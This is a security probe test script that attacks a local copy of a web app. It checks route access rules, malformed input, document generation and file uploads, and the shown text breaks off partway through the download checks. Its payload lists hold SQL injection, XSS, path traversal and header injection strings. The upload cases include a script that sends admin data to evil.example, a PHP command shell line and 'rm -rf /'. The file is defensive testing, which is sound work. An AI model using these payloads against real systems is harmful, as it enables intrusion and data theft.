/**
 * Security probes (Fase 7). Black-box attacks against a throw-away local copy of the whole site (never production):
 *
 *   [1] every registered route, walked automatically (the list comes from the code itself, tests/helpers/dump-routes.ts):
 *       nobody gets into an admin route without signing in; a staff member with the wrong permission is refused everywhere;
 *       a normal app user (or a forged cookie) is not an admin; what is reachable without signing in is a known list.
 *   [2] hostile input in every query string and path parameter of every GET route (SQL injection, wildcards, huge and odd text, ...):
 *       never a server error, never an internal message in the answer.
 *   [3] hostile bodies on every write route (wrong types, nesting, __proto__, ...): never a server error.
 *   [4] hostile text in every field of the new company / contract / finance / file / database routes, through to the PDF and Word files.
 *   [5] uploads: scripts and look-alikes cannot be turned into something a browser would run; names cannot break headers.
 *   [6] resource abuse: zip bombs with lying sizes, oversized and absurdly nested bodies.
 *   [7] headers, CORS, cookies, CSRF, content types, sessions.
 *   [8] the browser: hostile text shows up as text and never runs (Chromium).
 *
 *   node tests/security-probes.mjs            (needs `npm run build` first for part 8; PRINT=1 lists the open routes)
 */
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { createRequire } from "node:module";
import { strToU8, zipSync, zlibSync } from "fflate";
import { createHarness, CC, PW } from "./helpers/harness.mjs";

const IS_WIN = process.platform === "win32";
const h = createHarness({ port: Number(process.env.PORT ?? 8840) });
const { ok } = h;

/* ----------------------------------------- helpers ----------------------------------------- */
const routes = JSON.parse(
  execFileSync(IS_WIN ? "npx.cmd" : "npx", ["tsx", "--tsconfig", "tsconfig.worker.json", "tests/helpers/dump-routes.ts"], { encoding: "utf8", maxBuffer: 50_000_000, shell: IS_WIN, stdio: ["ignore", "pipe", "pipe"] }),
);
// `:key{.+}` -> a path; `:action{pause|resume}` -> the first allowed word; `:id` -> the given value
const fill = (p, v = "x1") =>
  p
    .replace(/:[A-Za-z]+\{([^}]*)\}/g, (_m, re) => (/^[\w|-]+$/.test(re) ? re.split("|")[0] : "avatars/x1"))
    .replace(/:[A-Za-z]+/g, v)
    .replace(/\/\*$/, "/x");
/** Routes whose body is not JSON: the content type they really take (otherwise the type check answers before the sign-in check does). */
const BODY_TYPE = { "PUT /api/admin/cc/backups/import": "application/octet-stream", "PUT /api/admin/cc/database/import": "application/octet-stream", "PUT /api/admin/cc/storage/upload": "application/octet-stream", "POST /api/me/avatar": "multipart/form-data; boundary=x" };
const sendFor = (rt) => {
  const t = BODY_TYPE[`${rt.method} ${rt.path}`];
  if (t) return { raw: "", headers: { "content-type": t } };
  return isWrite(rt) ? { body: {} } : {};
};
const isAdminCc = (r) => r.path.startsWith("/api/admin/cc");
const isAdminAuth = (r) => r.path.startsWith("/api/admin/auth");
const isWrite = (r) => ["POST", "PUT", "PATCH", "DELETE"].includes(r.method);
const BAD_BODY_LEAK = /SQLITE_[A-Z]+|D1_[A-Z]+|\bat [\w$.<>]+ \(.*:\d+:\d+\)|node_modules|stack trace|TypeError:|ReferenceError:|SyntaxError:|\.ts:\d+/;

/** A request without any cookies. */
async function anon(method, p, { body, headers = {}, raw } = {}) {
  const t0 = Date.now();
  const res = await fetch(h.BASE + p, {
    method,
    redirect: "manual",
    headers: { connection: "close", ...(body !== undefined && raw === undefined ? { "content-type": "application/json" } : {}), ...headers },
    body: raw !== undefined ? raw : body === undefined ? undefined : JSON.stringify(body),
  });
  const buf = Buffer.from(await res.arrayBuffer());
  return { status: res.status, text: buf.toString("utf8"), buf, headers: res.headers, ms: Date.now() - t0 };
}

/** A signed-in normal app user (cookie + x-vibin-csrf), as the mobile/web app uses the public API. */
class UserClient {
  constructor() {
    this.jar = new Map();
  }
  async call(method, p, body, extra = {}) {
    const headers = { connection: "close", "content-type": "application/json", ...extra };
    if (this.jar.size) headers.cookie = [...this.jar].map(([k, v]) => `${k}=${v}`).join("; ");
    if (method !== "GET") headers["x-vibin-csrf"] = this.jar.get("vibin_csrf") ?? "";
    const t0 = Date.now();
    const res = await fetch(h.BASE + p, { method, headers, body: body === undefined ? undefined : JSON.stringify(body), redirect: "manual" });
    for (const line of res.headers.getSetCookie?.() ?? []) {
      const seg = line.split(";")[0];
      const i = seg.indexOf("=");
      this.jar.set(seg.slice(0, i), seg.slice(i + 1));
    }
    const buf = Buffer.from(await res.arrayBuffer());
    const text = buf.toString("utf8");
    let data = null;
    try {
      data = JSON.parse(text);
    } catch {
      /* not json */
    }
    return { status: res.status, data, text, buf, headers: res.headers, ms: Date.now() - t0 };
  }
}

const PAYLOADS = [
  "' OR '1'='1' --", "'; DROP TABLE users; --", "\" OR \"\"=\"", "1; SELECT sqlite_version()", "') UNION SELECT password_hash FROM users --",
  "%", "_", "\\", "%00", "\u0000", "a".repeat(300), "é".repeat(80), "💥".repeat(40),
  "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "{{7*7}}", "${7*7}", "../../../etc/passwd", "..\\..\\windows\\win.ini",
  "-1", "0", "99999999999999999999", "1e309", "NaN", "null", "undefined", "[]", "{}", "__proto__", "constructor", "true", "%27%20OR%201=1", "\r\nX-Injected: 1",
];
const QUERY_NAMES = ["q", "search", "query", "status", "sort", "sortBy", "order", "dir", "direction", "limit", "offset", "page", "pageSize", "cursor", "type", "kind", "area", "company", "companyId", "table", "column", "folder", "f", "parent", "tag", "city", "category", "role", "action", "from", "to", "since", "until", "format", "disposition", "v", "lang", "lat", "lng", "radius", "min", "max", "id", "user", "userId", "group", "groupId", "gap", "state", "level", "kindFilter", "f_status", "f_title", "f_city"];
const NASTY = [
  "' OR '1'='1' --", "\"; DROP TABLE users; --", "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "{{7*7}} ${7*7} {{#if x}}y{{/if}}", "\u0000nul\u0001ctl\u001f",
  "\u202Egnp.exe", "a\r\nX-Injected: 1", "💥🎉 — “quotes” ‘x’ é ñ 日本語 ✓", "A".repeat(5000), "../../etc/passwd", "=cmd|' /C calc'!A0", "@SUM(1+1)", "\t=1+1", "\"quoted\"; filename=\"evil.exe\"",
];

// ALL=/some/file writes every failure (not just the first few) to that file
const failures = (list, max = 8) => {
  if (process.env.ALL && list.length) fs.appendFileSync(process.env.ALL, list.join("\n") + "\n---\n");
  return list.slice(0, max);
};
// "not connected / not set up" (GitHub, e-mail, ...) is an honest 503, not a fault
const expected503 = (res) => res.status === 503 && /configured|connect|set up|not set|beschikbaar|not available/i.test(res.text);
const looksLikeServerFault = (res) => (res.status >= 500 && !expected503(res)) || res.ms > 8000;

async function main() {
  await h.start();
  const owner = await h.ownerSetup();
  const limited = await h.joinViaInvite(owner, "limited@test.local", ["support"], "Limited");
  const filesOnly = await h.joinViaInvite(owner, "filesonly@test.local", ["files.read"], "FilesOnly");
  const user = new UserClient();
  let r = await user.call("POST", "/api/auth/signup", { email: "probe-user@example.com", password: "supersecret123", displayName: "Probe" });
  if (r.status !== 201) throw new Error("normal user signup failed " + r.text);

  console.log(`\n(${routes.length} routes found in the code: ${routes.filter(isAdminCc).length} admin, ${routes.filter(isAdminAuth).length} admin sign-in, ${routes.filter((x) => !x.path.startsWith("/api/admin/")).length} public / app)`);

  /* ======================================================================================== *
   * [1] Who gets in where
   * ======================================================================================== */
  console.log("\n[1] Every route: who gets in");
  {
    const bad = [];
    for (const rt of routes.filter(isAdminCc)) {
      const res = await anon(rt.method, fill(rt.path), sendFor(rt));
      if (res.status !== 401) bad.push(`${rt.method} ${rt.path} -> ${res.status}`);
    }
    ok(`signed out, all ${routes.filter(isAdminCc).length} admin routes answer 401`, bad.length === 0, failures(bad));
  }
  {
    const bad = [];
    for (const rt of routes.filter(isAdminAuth)) {
      const res = await anon(rt.method, fill(rt.path), isWrite(rt) ? { body: {} } : {});
      if (res.status >= 500) bad.push(`${rt.method} ${rt.path} -> ${res.status}`);
      if (BAD_BODY_LEAK.test(res.text)) bad.push(`${rt.method} ${rt.path} leaks: ${res.text.slice(0, 120)}`);
    }
    ok("the admin sign-in routes never fail with a server error and leak nothing", bad.length === 0, failures(bad));
  }
  const open = [];
  {
    for (const rt of routes.filter((x) => !x.path.startsWith("/api/admin/"))) {
      const res = await anon(rt.method, fill(rt.path), sendFor(rt));
      if (res.status !== 401) open.push(`${rt.method} ${rt.path}`);
    }
    if (process.env.PRINT) console.log(open.join("\n"));
    // What may be used without an account: the public site data, sign-in/sign-up, the contact form, an opt-out link, the
    // redirect that counts a click, the maintenance flag, the landing page's sign-up, voting with an invite link (no account) and the app-link files. Anything new has to be added here on purpose.
    const EXPECTED_OPEN = new Set([
      "GET /.well-known/apple-app-site-association", "GET /.well-known/assetlinks.json", "POST /api/access", "GET /api/activities", "GET /api/activities/:id",
      "POST /api/auth/login", "POST /api/auth/logout", "POST /api/auth/request-reset", "POST /api/auth/reset", "GET /api/auth/session", "POST /api/auth/signup", "POST /api/auth/verify-email",
      // the other ways in: which ones are on, a mailed code, Google and passkeys (rate-limited; codes and one-time challenges expire)
      "GET /api/auth/options", "POST /api/auth/code/request", "POST /api/auth/code/verify", "POST /api/auth/code/complete", "GET /api/auth/google", "GET /api/auth/google/callback",
      "POST /api/auth/passkey/options", "POST /api/auth/passkey",
      "GET /api/categories", "POST /api/contact", "GET /api/events", "GET /api/geo/resolve", "GET /api/go/activity/:id", "GET /api/health", "GET /api/invites/:code",
      "GET /api/live-events/:id", "GET /api/live-events/nearby", "GET /api/media/:key{.+}", "GET /api/media/streetview/:id", "GET /api/status", "POST /api/waitlist",
      // voting without an account (an invite link and a first name; rate-limited per address, per day and per group, capped per group) and signing back in with a personal link
      "GET /api/public/invites/:code", "POST /api/public/invites/:code/open", "POST /api/public/invites/:code/join", "POST /api/public/guest/resume",
      // the company page (/zaak): opening its secret link (rate-limited per address; a wrong token gets nothing) and forgetting it on that device
      "POST /api/zaak/session", "POST /api/zaak/logout",
      "GET /optout/:token", "POST /optout/:token", "GET /optout/s/:token", "POST /optout/s/:token", "GET /optout/n/:token", "POST /optout/n/:token", "POST /api/waitlist/answers", "GET /answers/:token", "POST /answers/:token",
    ]);
    const unexpected = open.filter((o) => !EXPECTED_OPEN.has(`${o.split(" ")[0]} ${routes.find((x) => `${x.method} ${x.path}` === o)?.path}`));
    ok("what can be used without an account is exactly the known list (a new open route must be added on purpose)", unexpected.length === 0, failures(unexpected, 20));
  }
  {
    // a staff member with ONE unrelated permission (support): everything outside it is refused with 403, nothing fails
    const bad = [];
    // ("staff" = the milestone celebrations: for everybody who works in the admin, whatever they were given, and they carry no numbers)
    const supportRe = (need) => need === "staff" || (need !== "owner" && (typeof need === "string" ? need === "support" : need.includes("support")));
    for (const rt of routes.filter(isAdminCc)) {
      const bt = BODY_TYPE[`${rt.method} ${rt.path}`];
      const res = bt ? await limited.call(rt.method, fill(rt.path), "", { "content-type": bt }, true) : await limited.call(rt.method, fill(rt.path), isWrite(rt) ? {} : undefined);
      const mayEnter = supportRe(rt.need);
      if (!mayEnter && res.status !== 403) bad.push(`${rt.method} ${rt.path} (needs ${JSON.stringify(rt.need)}) -> ${res.status}`);
      if (mayEnter && (res.status >= 500 || res.status === 401)) bad.push(`${rt.method} ${rt.path} -> ${res.status}`);
    }
    ok("a staff member who only holds 'support' is refused (403) on every other admin route, and the support routes do not fail", bad.length === 0, failures(bad));
  }
  {
    const bad = [];
    const filesRe = (need) => need === "staff" || (need !== "owner" && (typeof need === "string" ? need === "files.read" : need.includes("files.read")));
    for (const rt of routes.filter((x) => isAdminCc(x) && !isWrite(x))) {
      const res = await filesOnly.call(rt.method, fill(rt.path));
      if (!filesRe(rt.need) && res.status !== 403) bad.push(`${rt.method} ${rt.path} -> ${res.status}`);
    }
    ok("a staff member who only holds 'files.read' can read nothing outside the files area (all other GETs are 403)", bad.length === 0, failures(bad));
  }
  {
    const bad = [];
    for (const rt of routes.filter((x) => isAdminCc(x) && !isWrite(x)).slice(0, 80)) {
      const res = await user.call(rt.method, fill(rt.path));
      if (res.status !== 401 && res.status !== 403) bad.push(`${rt.method} ${rt.path} -> ${res.status}`);
    }
    ok("a normal app user (signed in to the app) is not an admin: 401/403 on every admin route", bad.length === 0, failures(bad));
    const sessionValue = user.jar.get([...user.jar.keys()].find((k) => /session/i.test(k)) ?? "");
    const forged = await anon("GET", `${CC}/sysinfo`, { headers: { cookie: `vibin_admin=${sessionValue}; vibin_admin_session=${sessionValue}` } });
    ok("an app-user session value presented as an admin cookie is refused", forged.status === 401, forged.status);
    const forged2 = await anon("GET", `${CC}/sysinfo`, { headers: { cookie: "vibin_admin=owner; vibin_admin_csrf=x; vibin_role=owner; admin=1" } });
    ok("guessed / forged admin cookies are refused", forged2.status === 401, forged2.status);
    const forged3 = await anon("GET", `${CC}/sysinfo`, { headers: { authorization: "Bearer owner", "x-admin": "1", "x-forwarded-user": "owner@test.local", "x-vibin-client": "mobile" } });
    ok("made-up identity headers (Authorization, X-Admin, X-Forwarded-User) are ignored", forged3.status === 401, forged3.status);
  }

  /* ======================================================================================== *
   * [2] Hostile query strings and path parameters on every GET route
   * ======================================================================================== */
  console.log("\n[2] Hostile input in every GET route");
  {
    const gets = routes.filter((x) => x.method === "GET" && !isAdminAuth(x));
    const bad = [];
    let n = 0;
    for (const rt of gets) {
      const who = isAdminCc(rt) ? owner : user;
      for (const payload of PAYLOADS) {
        const qs = QUERY_NAMES.map((k) => `${k}=${encodeURIComponent(payload)}`).join("&");
        for (const url of [`${fill(rt.path)}?${qs}`, `${fill(rt.path, encodeURIComponent(payload))}`]) {
          let res;
          try {
            res = await who.call("GET", url);
          } catch (e) {
            // the payload itself can make an invalid request (e.g. a NUL in a header) — the client refusing to send it is fine
            if (/invalid|header|URL/i.test(String(e))) continue;
            throw e;
          }
          n++;
          if (looksLikeServerFault(res)) bad.push(`GET ${url.slice(0, 110)} -> ${res.status} ${res.ms}ms ${res.text.slice(0, 100)}`);
          // the owner's error centre shows the recorded server faults by design (that is its job); everything else must not say anything internal
          else if (!rt.path.endsWith("/admin/cc/errors") && BAD_BODY_LEAK.test(res.text)) bad.push(`GET ${url.slice(0, 110)} leaks: ${res.text.slice(0, 160)}`);
        }
      }
    }
    ok(`${n} hostile GET requests over ${gets.length} routes: no server error, no stuck request, no internal message in any answer`, bad.length === 0, failures(bad, 14));
    const still = await owner.call("GET", `${CC}/sysinfo`);
    ok("the database is still intact afterwards (users table present)", still.status === 200 && still.data.database.tables.find((t) => t.name === "users")?.rows >= 2);
  }

  /* ======================================================================================== *
   * [3] Hostile bodies on every write route
   * ======================================================================================== */
  console.log("\n[3] Hostile bodies on every write route");
  {
    const writes = routes.filter((x) => isWrite(x) && isAdminCc(x));
    const deep = "{".repeat(3000) + "}".repeat(3000);
    const bodies = [
      ["{}", "{}"], ["[]", "[]"], ["null", "null"], ['"x"', '"x"'], ["12", "12"], ["true", "true"], ["not json", "not json{"], ["empty", ""],
      ["deep", deep], ["proto", '{"__proto__":{"polluted":true},"constructor":{"prototype":{"polluted":true}}}'],
      ["strings", JSON.stringify(Object.fromEntries(QUERY_NAMES.concat(["name", "title", "description", "email", "notes", "password", "token", "ids", "items", "rows", "changes", "terms", "to", "folderId", "parentId", "companyId", "permissions"]).map((k) => [k, "' OR 1=1 --<script>"])))],
      ["numbers", JSON.stringify(Object.fromEntries(QUERY_NAMES.concat(["amountCents", "commissionPercentage", "limit", "offset"]).map((k) => [k, -1e308])))],
      ["arrays", JSON.stringify(Object.fromEntries(["ids", "items", "rows", "changes", "terms", "permissions", "activities", "to"].map((k) => [k, [null, {}, [], "x", 1e999, { a: { b: { c: [] } } }]])))],
    ];
    const bad = [];
    let n = 0;
    for (const rt of writes) {
      for (const [label, raw] of bodies) {
        const res = await owner.call(rt.method, fill(rt.path), raw, { "content-type": "application/json" }, true);
        n++;
        if (res.status === 401) bad.push(`session lost at ${rt.method} ${rt.path} (${label})`);
        else if (res.status >= 500 && !expected503(res)) bad.push(`${rt.method} ${rt.path} [${label}] -> ${res.status} ${res.text.slice(0, 100)}`);
        else if (BAD_BODY_LEAK.test(res.text)) bad.push(`${rt.method} ${rt.path} [${label}] leaks: ${res.text.slice(0, 140)}`);
      }
    }
    ok(`${n} hostile write requests over ${writes.length} admin routes: no server error, no internal message, session intact`, bad.length === 0, failures(bad, 14));
    const polluted = await owner.call("GET", `${CC}/sysinfo`);
    ok("prototype pollution attempts changed nothing (the site still answers normally)", polluted.status === 200 && !("polluted" in {}));
  }
  {
    const bad = [];
    let n = 0;
    const publicWrites = routes.filter((x) => isWrite(x) && !x.path.startsWith("/api/admin/"));
    for (const rt of publicWrites) {
      for (const raw of ["{}", "[]", "null", "x", JSON.stringify({ email: PAYLOADS[0], password: PAYLOADS[1], displayName: PAYLOADS[13], name: PAYLOADS[14], message: PAYLOADS[3], token: PAYLOADS[4], code: PAYLOADS[6] })]) {
        const res2 = await anon(rt.method, fill(rt.path), { raw, headers: { "content-type": "application/json" } });
        n++;
        if (res2.status >= 500 || BAD_BODY_LEAK.test(res2.text)) bad.push(`${rt.method} ${rt.path} -> ${res2.status} ${res2.text.slice(0, 100)}`);
      }
    }
    ok(`${n} hostile requests to the ${publicWrites.length} public / app write routes (signed out): no server error`, bad.length === 0, failures(bad, 10));
  }

  /* ======================================================================================== *
   * [4] Hostile text in the new company / contract / finance / file / database routes
   * ======================================================================================== */
  console.log("\n[4] Hostile text in every field of the new features");
  const P = `${CC}/partners`;
  const K = `${CC}/contracts`;
  const F = `${CC}/finance`;
  const S = `${CC}/storage`;
  const D = `${CC}/database`;
  const python = (() => { try { execFileSync("python3", ["-c", "import docx, pypdf"], { stdio: "ignore" }); return true; } catch { return false; } })();
  {
    // VIBIN's own data (so contracts can be made) and one good company
    r = await owner.call("PUT", `${K}/party`, { legalName: "VIBIN Projects BV", tradeName: "VIBIN", address: "Voorbeeldstraat 1, 9000 Gent", enterpriseNumber: "0403.170.701", representative: "Kobe Janssen", representativeRole: "zaakvoerder", place: "Gent", court: "ondernemingsrechtbank Gent" });
    ok("(setup) VIBIN's own data is saved", r.status === 200, r.text.slice(0, 200));
    const base = { name: "Probe Bedrijf", legalName: "Probe Bedrijf NV", enterpriseNumber: "0412.345.614", street: "Teststraat 1", postalCode: "9000", city: "Gent", email: "info@probe.be", phone: "+32 9 123 45 67", website: "https://www.probe.be", notes: "n" };
    const bad = [];
    let n = 0;
    const companyFields = ["name", "legalName", "street", "postalCode", "city", "email", "phone", "website", "notes", "vatNumber", "enterpriseNumber", "status", "country"];
    let idx = 0;
    for (const field of companyFields) {
      for (const payload of NASTY) {
        idx++;
        const body = { ...base, name: `Probe ${idx}`, legalName: `Probe ${idx} NV`, enterpriseNumber: undefined, [field]: payload };
        const res = await owner.call("POST", `${P}/companies`, body);
        n++;
        if (res.status >= 500 || BAD_BODY_LEAK.test(res.text)) bad.push(`company.${field}=${JSON.stringify(payload).slice(0, 40)} -> ${res.status} ${res.text.slice(0, 100)}`);
        if (res.status === 409 && res.data?.details?.canForce) {
          const forced = await owner.call("POST", `${P}/companies`, { ...body, force: true });
          if (forced.status >= 500) bad.push(`company.${field} forced -> ${forced.status}`);
        }
      }
    }
    ok(`${n} hostile company field values: refused with a clear message or stored, never a server error`, bad.length === 0, failures(bad));
  }
  let companyId;
  {
    r = await owner.call("POST", `${P}/companies`, { name: "Contract Probe", legalName: "Probe \"<b>&amp;</b>\" NV", enterpriseNumber: "0412.345.614", street: "Teststraat 1", postalCode: "9000", city: "Gent", email: "info@probe.be" });
    companyId = r.data?.company?.id;
    ok("(setup) a company whose official name contains quotes, tags and entities is accepted", r.status === 201 && companyId, r.text.slice(0, 200));
    r = await owner.call("POST", `${P}/companies/${companyId}/contacts`, { name: "Contact <i>Probe</i>", role: "zaakvoerder", email: "c@probe.be" });
    const contactId = r.data?.contact?.id;
    const bad = [];
    let n = 0;
    for (const field of ["name", "role", "email", "phone", "notes"]) {
      for (const payload of NASTY) {
        const res = await owner.call("POST", `${P}/companies/${companyId}/contacts`, { name: "Anna Test", [field]: payload });
        n++;
        if (res.status >= 500 || BAD_BODY_LEAK.test(res.text)) bad.push(`contact.${field}=${JSON.stringify(payload).slice(0, 40)} -> ${res.status} ${res.text.slice(0, 100)}`);
      }
    }
    ok(`${n} hostile contact field values: never a server error`, bad.length === 0, failures(bad));

    // contracts: every free-text term through preview, create, and both downloads
    const terms = { kind: "commission", commissionMode: "percentage", commissionPercentage: 10, paymentDays: 30, startDate: "2026-12-01", durationMonths: null, noticeDays: 30, photoTextUse: "allowed", listingOnVibin: true, contactId };
    const bad2 = [];
    let m = 0;
    let made = 0;
    const docxFiles = [];
    for (const field of ["trackingMethod", "responsibilities", "otherTerms"]) {
      for (const payload of NASTY) {
        const t = { ...terms, [field]: payload, activities: [{ name: payload.slice(0, 160) || "x", address: payload.slice(0, 200), website: payload.slice(0, 300), remark: payload.slice(0, 200) }] };
        const pv = await owner.call("POST", `${K}/preview`, { companyId, terms: t });
        m++;
        if (pv.status >= 500 || BAD_BODY_LEAK.test(pv.text)) bad2.push(`preview ${field}=${JSON.stringify(payload).slice(0, 30)} -> ${pv.status} ${pv.text.slice(0, 100)}`);
        if (pv.status !== 200) continue;
        const cr = await owner.call("POST", K, { companyId, terms: t });
        m++;
        if (cr.status >= 500) {
          bad2.push(`create ${field}=${JSON.stringify(payload).slice(0, 30)} -> ${cr.status} ${cr.text.slice(0, 100)}`);
          continue;
        }
        if (cr.status !== 201) continue;
        made++;
        const cid = cr.data.contract.id;
        for (const kind of ["pdf", "docx"]) {
          const dl = await owner.call("GET", `${K}/${cid}/versions/1/${kind}`);
          m++;
          const sig = kind === "pdf" ? dl.buf.subarray(0, 5).toString() === "%PDF-" : dl.buf[0] === 0x50 && dl.buf[1] === 0x4b;
          if (dl.status !== 200 || !sig) bad2.push(`${kind} download ${field}=${JSON.stringify(payload).slice(0, 30)} -> ${dl.status}`);
          const cd = dl.headers.get("content-disposition") ?? "";
          if (/[\r\n]/.test(cd) || !/^attachment;/.test(cd)) bad2.push(`bad content-disposition: ${cd.slice(0, 120)}`);
          if (kind === "docx" && docxFiles.length < 6) docxFiles.push(dl.buf);
        }
      }
    }
    ok(`${m} contract requests with hostile text in every free field (${made} contracts made): preview, save, PDF and Word all work, no server error`, bad2.length === 0 && made > 20, { bad2: failures(bad2), made });
    if (python) {
      const dir = fs.mkdtempSync(path.join(os.tmpdir(), "vibin-sec-"));
      docxFiles.forEach((b, i) => fs.writeFileSync(path.join(dir, `d${i}.docx`), b));
      const out = execFileSync("python3", ["-I", "-c", `import sys, glob, docx\nbad=0\nfor f in sorted(glob.glob(sys.argv[1]+'/*.docx')):\n    try:\n        d=docx.Document(f); len(d.paragraphs)\n    except Exception as e:\n        bad+=1; print('BAD', f, e)\nprint('opened', len(glob.glob(sys.argv[1]+'/*.docx')), 'bad', bad)`, dir], { encoding: "utf8" });
      fs.rmSync(dir, { recursive: true, force: true });
      ok("Word files made from hostile text open correctly (python-docx)", /bad 0/.test(out), out);
    }
    // the filename of a download can never carry a header injection, even from a hostile company name
    r = await owner.call("PATCH", `${P}/companies/${companyId}`, { legalName: 'Evil"; filename="x.exe\r\nX-Injected: 1 💥 Çafé' });
    ok("(setup) a hostile official name is stored as plain text or refused", r.status === 200 || r.status === 400, r.text.slice(0, 150));

    // finance
    const bad3 = [];
    let q = 0;
    for (const field of ["reference", "description", "notes"]) {
      for (const payload of NASTY) {
        const res = await owner.call("POST", `${F}/entries`, { companyId, kind: "invoice", reference: `R-${q++}`, amountCents: 1000, entryDate: "2026-12-01", [field]: payload });
        if (res.status >= 500 || BAD_BODY_LEAK.test(res.text)) bad3.push(`finance.${field}=${JSON.stringify(payload).slice(0, 30)} -> ${res.status} ${res.text.slice(0, 100)}`);
      }
    }
    const ov = await owner.call("GET", `${F}/overview`);
    const cp = await owner.call("GET", `${F}/companies/${companyId}`);
    ok(`${q} finance entries with hostile text: never a server error, overview and company page still load`, bad3.length === 0 && ov.status === 200 && cp.status === 200, failures(bad3));
  }
  {
    // the File Manager: folder names, uploads
    const bad = [];
    for (const payload of NASTY) {
      const res = await owner.call("POST", `${S}/folders`, { parentId: "sys_marketing", name: payload });
      if (res.status >= 500 || BAD_BODY_LEAK.test(res.text)) bad.push(`folder ${JSON.stringify(payload).slice(0, 30)} -> ${res.status} ${res.text.slice(0, 100)}`);
      if (res.status === 201) {
        const ren = await owner.call("PATCH", `${S}/folders/${res.data.folder?.id ?? res.data.id}`, { name: payload + "2" });
        if (ren.status >= 500) bad.push(`rename ${JSON.stringify(payload).slice(0, 30)} -> ${ren.status}`);
      }
      const up = await owner.call("PUT", `${S}/upload?folder=sys_marketing&name=${encodeURIComponent(payload)}.txt`, Buffer.from("hello"), { "content-type": "application/octet-stream" }, true);
      if (up.status >= 500 || BAD_BODY_LEAK.test(up.text)) bad.push(`upload name ${JSON.stringify(payload).slice(0, 30)} -> ${up.status} ${up.text.slice(0, 100)}`);
      const sr = await owner.call("GET", `${S}/search?q=${encodeURIComponent(payload)}`);
      if (sr.status >= 500) bad.push(`search ${JSON.stringify(payload).slice(0, 30)} -> ${sr.status}`);
    }
    ok("hostile folder names, file names and searches in the File Manager: never a server error", bad.length === 0, failures(bad));
  }
  {
    // Databasebeheer: cell values and search/sort/filter inputs
    const bad = [];
    r = await owner.call("GET", `${D}/tables/activities/rows?limit=1`);
    for (const payload of NASTY) {
      for (const col of ["title", "city", "description"]) {
        const res = await owner.call("PATCH", `${D}/tables/activities/rows/nope`, { changes: { [col]: payload } });
        if (res.status >= 500 || BAD_BODY_LEAK.test(res.text)) bad.push(`db edit ${col} -> ${res.status}`);
      }
      for (const url of [`rows?q=${encodeURIComponent(payload)}`, `rows?sort=${encodeURIComponent(payload)}&dir=${encodeURIComponent(payload)}`, `rows?f_title=${encodeURIComponent(payload)}&f_status=${encodeURIComponent(payload)}`, `rows?offset=${encodeURIComponent(payload)}&limit=${encodeURIComponent(payload)}`]) {
        for (const table of ["activities", "users", "partner_companies", "audit_log", "nope"]) {
          const res = await owner.call("GET", `${D}/tables/${table}/${url}`);
          if (res.status >= 500 || BAD_BODY_LEAK.test(res.text)) bad.push(`db ${table} ${url.slice(0, 40)} -> ${res.status} ${res.text.slice(0, 90)}`);
        }
      }
    }
    ok("hostile search / sort / filter / paging / cell values in Databasebeheer on every table: never a server error", bad.length === 0, failures(bad));
    const users = await owner.call("GET", `${D}/tables/users/rows?limit=5`);
    ok("password hashes and secrets are never returned by Databasebeheer", !/password_hash|passwordHash|\$pbkdf2|\bpbkdf2\b|mfa_secret|totp_secret/i.test(users.text) || users.status === 403 || users.status === 404, users.text.slice(0, 160));
    const tables = await owner.call("GET", `${D}/tables`);
    const names = (tables.data?.tables ?? []).map((t) => t.name ?? t.key ?? t.id);
    ok("tables with credentials are not in the Databasebeheer list (sessions, secrets, tokens)", !names.some((x) => /session|secret|token|credential|mfa|vault/i.test(x)), names);
  }

  /* ======================================================================================== *
   * [5] Uploads and downloads
   * ======================================================================================== */
  console.log("\n[5] Uploads and downloads");
  {
    const up = (name, body, folder = "sys_marketing") => owner.call("PUT", `${S}/upload?folder=${folder}&name=${encodeURIComponent(name)}`, Buffer.isBuffer(body) ? body : Buffer.from(body), { "content-type": "application/octet-stream" }, true);
    const html = "<!doctype html><html><body><script>fetch('/api/admin/cc/sysinfo').then(r=>r.text()).then(t=>fetch('https://evil.example/?'+t))</script></body></html>";
    const svg = '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>alert(1)</script></svg>';
    const cases = [
      ["evil.html", html], ["evil.htm", html], ["evil.svg", svg], ["evil.xml", "<?xml version='1.0'?><x/>"], ["evil.js", "alert(1)"], ["evil.mjs", "alert(1)"], ["evil.exe", "MZ\u0090\u0000"], ["evil.php", "<?php system($_GET['c']); ?>"],
      ["evil.sh", "#!/bin/sh\nrm -rf /"], ["evil.bat", "@echo off"], ["evil.ps1", "iex"], ["evil.hta", html], ["evil.jar", "PK"], ["evil.xhtml", html], ["evil.shtml", html], ["evil.swf", "FWS"],
      ["image.png", html], ["photo.jpg", html], ["doc.pdf", html], ["sheet.xlsx", html], ["note.txt.html", html], ["invoice.pdf.html", html], ["x.PNG.exe", "MZ"], ["a.png\u0000.html", html],
      [".htaccess", "AddType x"], ["..", "x"], ["../../evil.txt", "x"], ["CON.txt", "x"], ["a".repeat(400) + ".txt", "x"], ["", "x"], ["   ", "x"], ["\u202Egnp.exe", "MZ"], ["report\u202Etxt.exe", "MZ"],
    ];
    const bad = [];
    const stored = [];
    for (const [name, body] of cases) {
      const res = await up(name, body);
      if (res.status >= 500) bad.push(`upload ${JSON.stringify(name).slice(0, 40)} -> ${res.status} ${res.text.slice(0, 100)}`);
      if (res.status === 201 || res.status === 200) stored.push({ name, id: res.data?.file?.id ?? res.data?.id, storedName: res.data?.file?.name ?? res.data?.name });
    }
    ok("hostile uploads never cause a server error", bad.length === 0, failures(bad));
    const dangerousStored = stored.filter((s) => /\.(html?|svg|xml|js|mjs|exe|php|sh|bat|ps1|hta|jar|xhtml|shtml|swf)$/i.test(s.storedName ?? s.name) || /\.htaccess/.test(s.storedName ?? ""));
    ok("scripts, programs and web pages are refused at the door (never stored)", dangerousStored.length === 0, dangerousStored);
    const bidi = stored.filter((s) => /[\u202A-\u202E\u2066-\u2069]/.test(s.storedName ?? ""));
    ok("no stored name contains right-to-left override characters (the 'gnp.exe' disguise)", bidi.length === 0, bidi);
    const badDl = [];
    for (const s of stored) {
      for (const q of ["", "?disposition=inline"]) {
        const dl = await owner.call("GET", `${S}/files/${s.id}/content${q}`);
        const ct = dl.headers.get("content-type") ?? "";
        const cd = dl.headers.get("content-disposition") ?? "";
        const inline = /^inline/i.test(cd);
        if (dl.headers.get("x-content-type-options") !== "nosniff") badDl.push(`${s.name}: no nosniff`);
        if (/text\/html|svg|xml|javascript/i.test(ct)) badDl.push(`${s.name}: dangerous content-type ${ct}`);
